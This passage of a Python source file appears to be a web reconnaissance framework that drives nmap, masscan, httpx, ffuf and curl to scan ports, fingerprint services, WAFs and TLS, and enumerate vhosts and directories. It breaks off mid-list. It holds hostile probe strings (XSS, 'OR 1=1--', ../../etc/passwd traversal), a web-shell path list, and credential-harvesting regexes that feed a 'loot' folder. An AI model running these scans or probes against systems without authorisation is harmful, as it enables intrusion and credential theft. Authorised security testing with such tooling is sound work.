#!/usr/bin/env python3
import argparse
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import time
import urllib.parse

VERSION = "3.0.0"
PHASE = "surface"

TIMEOUTS = {"short": 120, "normal": 900, "long": 7200, "crawl": 1800}

WORDLISTS = {
    "dirs": [
        "/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",
        "/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt",
        "/usr/share/wordlists/dirb/common.txt",
    ],
    "files": [
        "/usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt",
        "/usr/share/wordlists/dirb/common.txt",
    ],
    "vhost": [
        "/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt",
        "/usr/share/seclists/Discovery/DNS/namelist.txt",
    ],
    "params": [
        "/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt",
        "/usr/share/seclists/Discovery/Web-Content/api/objects.txt",
    ],
    "backup": ["/usr/share/seclists/Discovery/Web-Content/backup-files.txt"],
    "users": ["/usr/share/seclists/Usernames/top-usernames-shortlist.txt"],
    "paths": [
        "/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",
        "/usr/share/wordlists/dirb/common.txt",
    ],
}

FALLBACK = {
    "dirs": ["admin", "api", "app", "assets", "backup", "bin", "cgi-bin", "config", "console", "css", "dashboard", "docs", "download", "files", "images", "img", "include", "js", "logs", "old", "private", "server-status", "static", "tmp", "upload", "uploads", "vendor", "wp-admin", "wp-content", "wp-json"],
    "files": ["index.php", "index.html", "index.jsp", "index.aspx", "robots.txt", "sitemap.xml", "config.php", "settings.php", ".env", ".git/config", "composer.json", "package.json", "readme.md", "web.config", "Dockerfile"],
    "vhost": ["dev", "staging", "test", "qa", "admin", "internal", "intranet", "api", "portal", "vpn", "mail", "git", "jenkins", "grafana", "kibana", "prometheus"],
    "params": ["id", "page", "file", "path", "url", "cmd", "exec", "query", "search", "name", "user", "redirect", "view", "dir", "action", "debug", "lang", "template", "callback"],
    "backup": [".bak", ".old", ".orig", "~", ".swp", ".save", ".zip", ".tar.gz", ".sql", ".copy", ".1"],
    "users": ["admin", "root", "user", "test", "guest", "administrator"],
    "paths": ["admin", "api", "app", "backup", "config", "console", "debug", "dev", "docs", "files", "internal", "logs", "old", "private", "server-status", "static", "tmp", "upload", "uploads"],
}

CAPS = []


def A(name, out, steps, post=None, timeout="normal"):
    return {"name": " ".join(str(name).upper().split()), "out": out, "steps": steps, "post": post, "timeout": timeout}


def cap(cid, title, family, inputs, providers, actions, discover=None):
    CAPS.append({
        "id": cid,
        "title": title,
        "phase": PHASE,
        "family": family,
        "inputs": [{"name": n, "required": r, "default": d} for n, r, d in inputs],
        "providers": providers,
        "discover": discover,
        "actions": actions,
    })


def cu(*a):
    return ["curl", "-sk", "-m", "25", "-i", *a]


def cuo(*a):
    return ["curl", "-sk", "-m", "25", "-o", "-", *a]


ANSI = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")


def strip_ansi(t):
    return ANSI.sub("", t)


def dedupe(t):
    seen = set()
    out = []
    for line in t.splitlines():
        k = line.rstrip()
        if k and k not in seen:
            seen.add(k)
            out.append(k)
    return "\n".join(out)


def sort_unique(t):
    return "\n".join(sorted(set(x for x in (l.strip() for l in t.splitlines()) if x)))


def json_pretty(t):
    try:
        return json.dumps(json.loads(t), indent=2)
    except Exception:
        return t


def grep_rce(t):
    pat = re.compile(r"(uid=\d+|gid=\d+|groups=|^[a-z0-9_.-]+$|Linux \S+|Microsoft Windows|Darwin Kernel|root:|\bwww-data\b|\bapache\b|\bnginx\b)")
    hits = [l.strip() for l in t.splitlines() if pat.search(l)]
    return "\n".join(hits) if hits else t


def grep_creds(t):
    pat = re.compile(r"(AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|-----BEGIN [A-Z ]+PRIVATE KEY-----|gh[pousr]_[A-Za-z0-9]{20,}|xox[baprs]-|sk_live_|sk_test_|password|passwd|secret|token|api[_-]?key|DB_|DATABASE_URL|AWS_|SMTP_)", re.I)
    hits = [l.strip() for l in t.splitlines() if pat.search(l)]
    return "\n".join(hits) if hits else t


def grep_paths(t):
    pat = re.compile(r"(^/|/[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+|\.\./|root:x:|/etc/|/home/|/var/|C:\\\\|/root/|/proc/)")
    hits = [l.strip() for l in t.splitlines() if pat.search(l)]
    return "\n".join(hits) if hits else t


def grep_urls(t):
    pat = re.compile(r"https?://[^\s\"'<>]+")
    return "\n".join(sorted(set(pat.findall(t))))


class Ctx:
    def __init__(self, target, outdir, inputs):
        self.target = target
        self.outdir = outdir
        self.rawdir = os.path.join(outdir, "raw")
        self.artifacts = os.path.join(outdir, "artifacts")
        self.markers = os.path.join(outdir, "markers")
        self.loot = os.path.join(outdir, "loot")
        for d in (self.rawdir, self.artifacts, self.markers, self.loot):
            os.makedirs(d, exist_ok=True)
        self.inputs = dict(inputs)
        url = target if "://" in target else "https://" + target
        p = urllib.parse.urlsplit(url)
        self.tokens = {
            "target": target,
            "url": url,
            "outdir": outdir,
            "artifacts": self.artifacts,
            "markers": self.markers,
            "loot": self.loot,
            "targets": "",
            "host": p.hostname or target,
            "scheme": p.scheme or "https",
            "port": str(p.port or (443 if (p.scheme or "https") == "https" else 80)),
        }
        self.tokens["base"] = "{}://{}:{}".format(self.tokens["scheme"], self.tokens["host"], self.tokens["port"])
        self.tokens["root"] = "{}://{}".format(self.tokens["scheme"], self.tokens["host"])
        for k, v in self.inputs.items():
            if v:
                self.tokens[k] = str(v)
        self.missing = set()
        self.clean = []
        self.files = []

    def render(self, s):
        s = re.sub(r"\{wl:([a-z_]+)\}", lambda m: self.wordlist(m.group(1)), s)
        return re.sub(r"\{([a-z_]+)\}", lambda m: self.tokens.get(m.group(1), ""), s)

    def wordlist(self, key):
        for path in WORDLISTS.get(key, []):
            if os.path.exists(path):
                return path
        path = os.path.join(self.artifacts, "wl_{}.txt".format(key))
        if not os.path.exists(path):
            with open(path, "w") as f:
                f.write("\n".join(FALLBACK.get(key, [])) + "\n")
        return path

    def marker(self, name, body):
        path = os.path.join(self.markers, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            f.write(body)
        return path

    def step(self, label, binary, argv, act):
        raw = os.path.join(self.rawdir, act["out"] + ".raw")
        os.makedirs(os.path.dirname(raw), exist_ok=True)
        exe = shutil.which(binary)
        if not exe:
            self.missing.add(binary)
            with open(raw, "a") as f:
                f.write("=== [{}] provider={}\ncmd: <binary missing>\nexit: 127\n---\n".format(label, binary))
            return
        args = [exe] + [self.render(a) for a in argv[1:]]
        limit = TIMEOUTS.get(act["timeout"], TIMEOUTS["normal"])
        with open(raw, "a") as f:
            f.write("=== [{}] provider={}\ncmd: {}\n".format(label, binary, " ".join(args)))
            try:
                r = subprocess.run(args, capture_output=True, text=True, errors="replace", timeout=limit)
                body = (r.stdout or "") + (("\n" + r.stderr) if r.stderr else "")
                rc = r.returncode
            except subprocess.TimeoutExpired as e:
                body = (e.stdout.decode(errors="replace") if isinstance(e.stdout, bytes) else (e.stdout or "")) + "\n<TIMEOUT>"
                rc = 124
            except Exception as e:
                body = "<ERROR> {}".format(e)
                rc = 1
            f.write("exit: {}\n---\n{}\n".format(rc, body))
        self.clean.append(strip_ansi(body))

    def flush(self, act):
        text = "\n".join(self.clean)
        if act.get("post"):
            text = act["post"](text)
        out = os.path.join(self.outdir, act["out"])
        os.makedirs(os.path.dirname(out), exist_ok=True)
        with open(out, "w") as f:
            f.write(text + "\n")
        digest = hashlib.sha256(text.encode()).hexdigest()
        with open(out + ".sha256", "w") as f:
            f.write(digest + "\n")
        print(text)
        print("\n[out_file] {}".format(out))
        print("[sha256] {}".format(digest))
        if self.missing:
            print("[missing_tools] {}".format(",".join(sorted(self.missing))))


def discover_live(ctx):
    path = os.path.join(ctx.artifacts, "live_targets.txt")
    hosts = []
    exe = shutil.which("httpx")
    if exe:
        try:
            r = subprocess.run([exe, "-silent", "-u", ctx.tokens["url"], "-ports", "80,443,8080,8443,8000,8888,3000,5000"], capture_output=True, text=True, timeout=300)
            hosts = [l.strip() for l in r.stdout.splitlines() if l.strip()]
        except Exception:
            hosts = []
    if not hosts:
        hosts = [ctx.tokens["url"]]
    with open(path, "w") as f:
        f.write("\n".join(hosts) + "\n")
    ctx.tokens["targets"] = path
    return path


def discover_dirs(ctx):
    path = os.path.join(ctx.artifacts, "found_dirs.txt")
    exe = shutil.which("ffuf")
    found = []
    if exe:
        try:
            r = subprocess.run([exe, "-u", ctx.tokens["url"] + "/FUZZ", "-w", ctx.wordlist("dirs"), "-mc", "200,204,301,302,307,401,403", "-ac", "-acc", "-t", "40", "-timeout", "12", "-s"], capture_output=True, text=True, timeout=600)
            for line in r.stdout.splitlines():
                seg = line.split()
                if seg:
                    found.append(ctx.tokens["url"].rstrip("/") + "/" + seg[0].strip("/"))
        except Exception:
            found = []
    if not found:
        found = [ctx.tokens["url"]]
    with open(path, "w") as f:
        f.write("\n".join(found) + "\n")
    ctx.tokens["targets"] = path
    return path


def discover_params(ctx):
    path = os.path.join(ctx.artifacts, "live_params.txt")
    names = FALLBACK["params"]
    for wl in WORDLISTS["params"]:
        if os.path.exists(wl):
            with open(wl) as f:
                names = [l.strip() for l in f if l.strip()][:120]
            break
    urls = ["{}?{}={}".format(ctx.tokens["url"].rstrip("/"), n, "1") for n in names]
    with open(path, "w") as f:
        f.write("\n".join(urls) + "\n")
    ctx.tokens["targets"] = path
    return path


def discover_shell(ctx):
    path = os.path.join(ctx.artifacts, "shell_candidates.txt")
    cands = ["shell.php", "cmd.php", "exec.php", "console", "actuator/env", "actuator/heapdump", "jolokia/exec", "manager/html", "script", "api/v1/exec", "cgi-bin/", "server-status"]
    shell = ctx.tokens.get("shell") or "shell.php"
    urls = [ctx.tokens["url"].rstrip("/") + "/" + shell]
    urls += [ctx.tokens["url"].rstrip("/") + "/" + c for c in cands]
    with open(path, "w") as f:
        f.write("\n".join(urls) + "\n")
    ctx.tokens["targets"] = path
    return path


cap("surface.httpx-probe", "Live host, scheme and status probing", "probe",
    [("target", True, None), ("ports", False, "80,443,8080,8443,8000,8888")],
    ["httpx", "dnsx", "curl"],
    [
        A("probe target", "output/live.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{target}", "-ports", "{ports}", "-status-code", "-title", "-tech-detect", "-follow-redirects", "-threads", "30"])], post=dedupe),
        A("probe http", "output/live_http.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{host}", "-ports", "{ports}", "-no-fallback", "-scheme", "http"])], post=dedupe),
        A("probe https", "output/live_https.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{host}", "-ports", "{ports}", "-no-fallback", "-scheme", "https"])], post=dedupe),
        A("probe status", "output/status.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{url}", "-mc", "all", "-status-code", "-path", "/"])], post=dedupe),
        A("probe cdn", "output/live_cdn.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{url}", "-cdn", "-cdn-name"])], post=dedupe),
        A("probe tls", "output/live_tls.txt", [("httpx", "httpx", ["httpx", "-silent", "-u", "{url}", "-tls-grab", "-json"])], post=json_pretty),
        A("probe headers", "output/headers.txt", [("curl", "curl", cu("-X", "HEAD", "{url}"))], post=dedupe),
        A("probe redirect", "output/redirect.txt", [("curl", "curl", cuo("-L", "-w", "\n%{url_effective} %{http_code} %{num_redirects}\n", "{url}"))]),
        A("probe timing", "output/timing.txt", [("curl", "curl", cuo("-o", "/dev/null", "-w", "dns=%{time_namelookup} connect=%{time_connect} tls=%{time_appconnect} total=%{time_total}\n", "{url}"))]),
        A("probe dns", "output/dns.txt", [("dnsx", "dnsx", ["dnsx", "-silent", "-a", "-resp", "-d", "{host}"])]),
        A("probe chain", "output/chain.txt", [("httpx", "httpx", ["httpx", "-silent", "-l", "{targets}", "-mc", "200,201,204,301,302,401,403", "-status-code"])], post=dedupe, timeout="crawl"),
    ], discover=discover_live)

cap("surface.port-scan", "Port discovery and reachability", "probe",
    [("target", True, None), ("top_ports", False, "1000"), ("rate", False, "2000")],
    ["naabu", "masscan", "nmap", "rustscan"],
    [
        A("scan top", "output/ports_top.txt", [("naabu", "naabu", ["naabu", "-host", "{host}", "-top-ports", "{top_ports}", "-rate", "{rate}", "-silent"])], post=sort_unique),
        A("scan full", "output/ports_full.txt", [("naabu", "naabu", ["naabu", "-host", "{host}", "-p", "-", "-rate", "{rate}", "-silent"])], post=sort_unique, timeout="long"),
        A("scan masscan", "output/ports_masscan.txt", [("masscan", "masscan", ["masscan", "{host}", "-p1-65535", "--rate", "{rate}", "--wait", "3"])], post=sort_unique, timeout="long"),
        A("scan rustscan", "output/ports_rustscan.txt", [("rustscan", "rustscan", ["rustscan", "-a", "{host}", "--range", "1-65535", "--ulimit", "5000", "-g"])], post=sort_unique, timeout="long"),
        A("scan nmap top", "output/ports_nmap.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "--top-ports", "{top_ports}", "-T4", "--open", "-oG", "-", "{host}"])], post=dedupe),
        A("scan udp", "output/ports_udp.txt", [("nmap", "nmap", ["nmap", "-Pn", "-sU", "--top-ports", "50", "-T4", "--open", "-oG", "-", "{host}"])], post=dedupe, timeout="long"),
        A("scan live", "output/ports_live.txt", [("naabu", "naabu", ["naabu", "-list", "{targets}", "-top-ports", "{top_ports}", "-silent"])], post=sort_unique),
        A("scan verify", "output/ports_verify.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sT", "--open", "-p", "22,80,443,445,3306,5432,6379,8080,8443,9200", "-oG", "-", "{host}"])], post=dedupe),
        A("scan firewall", "output/ports_filtered.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sA", "--top-ports", "200", "-T4", "-oG", "-", "{host}"])], post=dedupe),
        A("scan banner", "output/ports_banner.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sV", "--version-intensity", "2", "--top-ports", "100", "-oG", "-", "{host}"])], post=dedupe, timeout="long"),
        A("scan summary", "output/ports_summary.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sS", "-O", "--osscan-limit", "--top-ports", "50", "-oG", "-", "{host}"])], post=dedupe, timeout="long"),
    ])

cap("surface.service-id", "Service and daemon identification", "probe",
    [("target", True, None), ("port", False, "80")],
    ["nmap", "curl", "nc", "tlsx"],
    [
        A("id service", "output/service.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sV", "-sC", "-p", "{port}", "--script", "banner,http-title,http-headers", "-oN", "-", "{host}"])], post=dedupe),
        A("id scripts", "output/service_scripts.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "default,vuln", "-oN", "-", "{host}"])], post=dedupe, timeout="long"),
        A("id banner", "output/service_banner.txt", [("nc", "nc", ["nc", "-nv", "-w", "5", "{host}", "{port}"])], timeout="short"),
        A("id http", "output/service_http.txt", [("curl", "curl", cu("{url}"))], post=dedupe),
        A("id cert", "output/service_cert.txt", [("tlsx", "tlsx", ["tlsx", "-host", "{host}:{port}", "-san", "-cn", "-expired", "-self-signed", "-silent"])], post=dedupe),
        A("id ssh", "output/service_ssh.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "22", "--script", "ssh2-enum-algos,ssh-hostkey", "-oN", "-", "{host}"])], post=dedupe),
        A("id smb", "output/service_smb.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "445", "--script", "smb-os-discovery,smb2-security-mode", "-oN", "-", "{host}"])], post=dedupe),
        A("id db", "output/service_db.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "1433,3306,5432,6379,9200,27017", "--script", "banner", "-oN", "-", "{host}"])], post=dedupe),
        A("id udp", "output/service_udp.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-sU", "-p", "53,69,123,161,500", "--script", "banner", "-oN", "-", "{host}"])], post=dedupe, timeout="long"),
        A("id os", "output/service_os.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-O", "--osscan-guess", "-oN", "-", "{host}"])], post=dedupe, timeout="long"),
        A("id ttl", "output/service_ttl.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "--packet-trace", "-p", "{port}", "-oN", "-", "{host}"])], post=dedupe),
    ])

cap("surface.tech-detect", "Technology and framework fingerprinting", "fingerprint",
    [("target", True, None)],
    ["whatweb", "curl", "nmap"],
    [
        A("tech whatweb", "output/tech_whatweb.txt", [("whatweb", "whatweb", ["whatweb", "--color=never", "-a", "3", "{url}"])], post=strip_ansi),
        A("tech headers", "output/tech_headers.txt", [("curl", "curl", cu("-X", "HEAD", "{url}"))], post=dedupe),
        A("tech meta", "output/tech_meta.txt", [("curl", "curl", cuo("{url}"))], post=dedupe),
        A("tech generator", "output/tech_generator.txt", [("curl", "curl", cuo("{url}"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"generator|wp-content|drupal|joomla|laravel|csrf|spring|jsessionid|asp.net", l, re.I))),
        A("tech cms", "output/tech_cms.txt", [("curl", "curl", cuo("-w", "\n%{http_code}\n", "{url}/wp-login.php", "{url}/administrator/", "{url}/user/login"))], post=dedupe),
        A("tech framework", "output/tech_framework.txt", [("curl", "curl", cuo("{url}/composer.json", "{url}/package.json", "{url}/Gemfile", "{url}/requirements.txt"))], post=dedupe),
        A("tech server", "output/tech_server.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "http-server-header,http-git", "-oN", "-", "{host}"])], post=dedupe),
        A("tech favicon", "output/tech_favicon.txt", [("curl", "curl", cuo("-w", "\n%{http_code} %{size_download}\n", "{url}/favicon.ico"))], post=dedupe),
        A("tech cookies", "output/tech_cookies.txt", [("curl", "curl", cu("-D", "-", "{url}"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"set-cookie|server|x-powered|x-aspnet|x-generator", l, re.I))),
        A("tech robots", "output/tech_robots.txt", [("curl", "curl", cuo("{url}/robots.txt"))], post=dedupe),
        A("tech errors", "output/tech_errors.txt", [("curl", "curl", cuo("{url}/does-not-exist-84n"))], post=dedupe),
    ])

cap("surface.waf-detect", "WAF, proxy and filtering detection", "fingerprint",
    [("target", True, None)],
    ["wafw00f", "curl", "nmap"],
    [
        A("waf probe", "output/waf.txt", [("wafw00f", "wafw00f", ["wafw00f", "-a", "{url}"])], post=strip_ansi),
        A("waf nmap", "output/waf_nmap.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "http-waf-detect,http-waf-fingerprint", "-oN", "-", "{host}"])], post=dedupe),
        A("waf headers", "output/waf_headers.txt", [("curl", "curl", cu("-X", "HEAD", "{url}"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"server|via|x-cache|x-sucuri|cf-ray|akamai|incap|barra|waf", l, re.I))),
        A("waf block", "output/waf_block.txt", [("curl", "curl", cuo("{url}/?x=<script>alert(1)</script>"))], post=dedupe),
        A("waf quote", "output/waf_quote.txt", [("curl", "curl", cuo("{url}/?q=%27%20OR%201%3D1--"))], post=dedupe),
        A("waf traversal", "output/waf_traversal.txt", [("curl", "curl", cuo("{url}/?f=../../../../etc/passwd"))], post=dedupe),
        A("waf long", "output/waf_long.txt", [("curl", "curl", cuo("-w", "\n%{http_code} %{size_download}\n", "{url}/?p=" + "A" * 4000))], post=dedupe),
        A("waf method", "output/waf_method.txt", [("curl", "curl", cu("-X", "TRACE", "{url}"))], post=dedupe),
        A("waf rate", "output/waf_rate.txt", [("curl", "curl", cuo("-w", "%{http_code} %{time_total}\n", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}", "{url}"))]),
        A("waf status", "output/waf_status.txt", [("curl", "curl", cuo("-o", "/dev/null", "-w", "%{http_code}\n", "{url}/.htaccess", "{url}/.git/config", "{url}/admin"))], post=dedupe),
        A("waf verdict", "output/waf_verdict.txt", [("curl", "curl", cuo("-o", "/dev/null", "-w", "baseline=%{http_code}\n", "{url}"))]),
    ])

cap("surface.cdn-detect", "CDN, edge and origin exposure", "fingerprint",
    [("target", True, None)],
    ["cdncheck", "dig", "curl"],
    [
        A("cdn check", "output/cdn.txt", [("cdncheck", "cdncheck", ["cdncheck", "-i", "{host}", "-silent", "-resp"])], post=dedupe),
        A("cdn cname", "output/cdn_cname.txt", [("dig", "dig", ["dig", "+short", "CNAME", "{host}"])], post=sort_unique),
        A("cdn a", "output/cdn_a.txt", [("dig", "dig", ["dig", "+short", "A", "{host}"])], post=sort_unique),
        A("cdn ns", "output/cdn_ns.txt", [("dig", "dig", ["dig", "+short", "NS", "{host}"])], post=sort_unique),
        A("cdn mx", "output/cdn_mx.txt", [("dig", "dig", ["dig", "+short", "MX", "{host}"])], post=sort_unique),
        A("cdn txt", "output/cdn_txt.txt", [("dig", "dig", ["dig", "+short", "TXT", "{host}"])], post=dedupe),
        A("cdn headers", "output/cdn_headers.txt", [("curl", "curl", cu("-X", "HEAD", "{url}"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"via|server|cf-ray|x-cache|x-served-by|x-amz|x-fastly|x-azure", l, re.I))),
        A("cdn cert", "output/cdn_cert.txt", [("curl", "curl", cuo("-v", "https://{host}", "-o", "/dev/null"))], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"subject:|issuer:|CN=", l))),
        A("cdn origin", "output/cdn_origin.txt", [("dig", "dig", ["dig", "+short", "A", "direct.{host}"])], post=sort_unique),
        A("cdn redirect", "output/cdn_redirect.txt", [("curl", "curl", cuo("-w", "\n%{url_effective} %{http_code}\n", "http://{host}"))]),
        A("cdn verdict", "output/cdn_verdict.txt", [("curl", "curl", cuo("-w", "\n%{remote_ip} %{http_code}\n", "{url}"))]),
    ])

cap("surface.tls-audit", "TLS configuration and certificate audit", "fingerprint",
    [("target", True, None), ("port", False, "443")],
    ["tlsx", "sslscan", "testssl.sh", "openssl", "jarm"],
    [
        A("tls grab", "output/tls.txt", [("tlsx", "tlsx", ["tlsx", "-host", "{host}:{port}", "-san", "-cn", "-so", "-expired", "-self-signed", "-tls-version", "-cipher", "-silent"])], post=dedupe),
        A("tls scan", "output/tls_scan.txt", [("sslscan", "sslscan", ["sslscan", "--no-colour", "{host}:{port}"])], post=strip_ansi),
        A("tls testssl", "output/tls_testssl.txt", [("testssl.sh", "testssl.sh", ["testssl.sh", "--quiet", "--color", "0", "{host}:{port}"])], post=strip_ansi, timeout="long"),
        A("tls cert", "output/tls_cert.txt", [("openssl", "openssl", ["openssl", "s_client", "-connect", "{host}:{port}", "-servername", "{host}", "-showcerts"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"subject=|issuer=|notBefore|notAfter|BEGIN CERT", l))),
        A("tls protocols", "output/tls_protocols.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "ssl-enum-ciphers", "-oN", "-", "{host}"])], post=dedupe, timeout="long"),
        A("tls jarm", "output/tls_jarm.txt", [("jarm", "jarm", ["jarm", "{host}:{port}"])], post=dedupe),
        A("tls heartbleed", "output/tls_heartbleed.txt", [("nmap", "nmap", ["nmap", "-Pn", "-n", "-p", "{port}", "--script", "ssl-heartbleed,ssl-poodle,ssl-dh-params", "-oN", "-", "{host}"])], post=dedupe),
        A("tls expiry", "output/tls_expiry.txt", [("openssl", "openssl", ["openssl", "s_client", "-connect", "{host}:{port}", "-servername", "{host}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"notAfter|verify", l))),
        A("tls san", "output/tls_san.txt", [("openssl", "openssl", ["openssl", "s_client", "-connect", "{host}:{port}", "-servername", "{host}"])], post=lambda t: "\n".join(l for l in t.splitlines() if "DNS:" in l)),
        A("tls chain", "output/tls_chain.txt", [("openssl", "openssl", ["openssl", "s_client", "-connect", "{host}:{port}", "-servername", "{host}", "-CAfile", "/etc/ssl/certs/ca-certificates.crt"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"depth=|verify", l))),
        A("tls grade", "output/tls_grade.txt", [("testssl.sh", "testssl.sh", ["testssl.sh", "--quiet", "--severity", "LOW", "{host}:{port}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"LOW|MEDIUM|HIGH|CRITICAL|offered", l)), timeout="long"),
    ])

cap("surface.favicon-hash", "Favicon fingerprint and product matching", "fingerprint",
    [("target", True, None)],
    ["curl", "python3"],
    [
        A("fav fetch", "output/favicon.txt", [("curl", "curl", ["curl", "-sk", "-o", "{artifacts}/favicon.ico", "-w", "%{http_code} %{size_download} %{content_type}\n", "{url}/favicon.ico"])]),
        A("fav mmh3", "output/favicon_mmh3.txt", [("python3", "python3", ["python3", "-c", "import sys,mmh3,base64;d=open(sys.argv[1],'rb').read();print(mmh3.hash(base64.encodebytes(d)))", "{artifacts}/favicon.ico"])]),
        A("fav sha256", "output/favicon_sha256.txt", [("sha256sum", "sha256sum", ["sha256sum", "{artifacts}/favicon.ico"])]),
        A("fav md5", "output/favicon_md5.txt", [("md5sum", "md5sum", ["md5sum", "{artifacts}/favicon.ico"])]),
        A("fav paths", "output/favicon_paths.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{size_download} %{url_effective}\n", "{url}/favicon.png", "{url}/apple-touch-icon.png", "{url}/images/favicon.ico", "{url}/static/favicon.ico"])], post=dedupe),
        A("fav default", "output/favicon_default.txt", [("curl", "curl", ["curl", "-sk", "-o", "{artifacts}/favicon_root.ico", "-w", "%{http_code} %{size_download}\n", "{root}/favicon.ico"])]),
        A("fav 404", "output/favicon_404.txt", [("curl", "curl", ["curl", "-sk", "-o", "{artifacts}/favicon_404.ico", "-w", "%{http_code} %{size_download}\n", "{url}/zzz-not-found.ico"])]),
        A("fav size", "output/favicon_size.txt", [("stat", "stat", ["stat", "-c", "%s %n", "{artifacts}/favicon.ico"])]),
        A("fav type", "output/favicon_type.txt", [("file", "file", ["file", "{artifacts}/favicon.ico"])]),
        A("fav html", "output/favicon_html.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"favicon|apple-touch|shortcut icon", l, re.I))),
        A("fav verdict", "output/favicon_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "root=%{http_code} host=%{remote_ip}\n", "{url}/favicon.ico"])]),
    ])

cap("surface.vhost-enum", "Virtual host and routing enumeration", "discovery",
    [("target", True, None)],
    ["ffuf", "gobuster", "curl"],
    [
        A("vhost fuzz", "output/vhost.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}", "-H", "Host: FUZZ.{host}", "-w", "{wl:vhost}", "-mc", "all", "-ac", "-acc", "-t", "40", "-timeout", "12", "-s"])], post=sort_unique, timeout="crawl"),
        A("vhost gobuster", "output/vhost_gobuster.txt", [("gobuster", "gobuster", ["gobuster", "vhost", "-u", "{url}", "-w", "{wl:vhost}", "--append-domain", "-q"])], post=sort_unique, timeout="crawl"),
        A("vhost header", "output/vhost_header.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}", "{url}"])], post=dedupe),
        A("vhost wildcard", "output/vhost_wildcard.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: zzz-not-real.{host}", "{url}"])], post=dedupe),
        A("vhost default", "output/vhost_default.txt", [("curl", "curl", ["curl", "-sk", "-i", "{root}"])], post=dedupe),
        A("vhost ip", "output/vhost_ip.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}", "{root}"])], post=dedupe),
        A("vhost xfh", "output/vhost_xfh.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Forwarded-Host: internal.{host}", "{url}"])], post=dedupe),
        A("vhost abs", "output/vhost_abs.txt", [("curl", "curl", ["curl", "-sk", "-i", "{root}/"])], post=dedupe),
        A("vhost tls", "output/vhost_tls.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}", "{base}/"])], post=dedupe),
        A("vhost paths", "output/vhost_paths.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:paths}", "-mc", "200,301,302,401,403", "-ac", "-s"])], post=sort_unique, timeout="crawl"),
        A("vhost verdict", "output/vhost_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "host=%{http_code} base=%{remote_ip}\n", "{url}"])]),
    ])

cap("surface.dir-brute", "Directory and file content discovery", "discovery",
    [("target", True, None), ("threads", False, "40")],
    ["ffuf", "feroxbuster", "dirsearch", "gobuster"],
    [
        A("dir ffuf", "output/dirs.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:dirs}", "-mc", "200,204,301,302,307,401,403", "-ac", "-acc", "-t", "{threads}", "-timeout", "12", "-s", "-of", "json", "-o", "{artifacts}/dirs.json"])], post=sort_unique, timeout="crawl"),
        A("dir files", "output/files.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:files}", "-mc", "200,204,301,302,401,403", "-ac", "-acc", "-s"])], post=sort_unique, timeout="crawl"),
        A("dir ferox", "output/dirs_ferox.txt", [("feroxbuster", "feroxbuster", ["feroxbuster", "-u", "{url}", "-w", "{wl:dirs}", "-t", "{threads}", "-d", "2", "-s", "200", "204", "301", "302", "307", "401", "403", "--no-state", "-q"])], post=sort_unique, timeout="crawl"),
        A("dir dirsearch", "output/dirs_dirsearch.txt", [("dirsearch", "dirsearch", ["dirsearch", "-u", "{url}", "-w", "{wl:dirs}", "-t", "{threads}", "--format=plain", "-q"])], post=sort_unique, timeout="crawl"),
